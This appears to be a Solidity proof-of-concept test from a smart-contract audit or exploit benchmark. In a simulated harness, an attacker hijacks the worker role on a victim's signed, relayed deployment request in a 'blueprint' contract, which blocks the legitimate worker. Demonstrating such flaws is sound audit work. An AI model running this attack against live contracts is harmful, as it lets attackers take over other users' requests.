// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xA11CE);
        nft.mint(victim, 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Probe 1: normal user request, worker legitimately picks it up
        bytes32 projA = keccak256("projA");
        vm.prank(address(0xCAFE));
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projA, "proposalA", "server");
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (projA, reqA))
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Victim signs; relayer submits createAgentWithSigWithNFT with dummy worker
        bytes32 projB = keccak256("projB");
        (bytes memory sig, ) = generateSignature(projB, "proposalB", "server");
        vm.prank(address(0xCAFE));
        bytes32 reqB = blueprint.createAgentWithSigWithNFT(projB, "proposalB", address(0), "server", sig, 1);

        // Attacker hijacks the worker role on the victim's request
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projB, reqB);

        // Probe 2: legitimate worker can no longer pick up the victim's fresh request
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (projB, reqB))
        );
        assertFalse(okAfter, "worker hijack did not block legitimate pickup");
    }
}
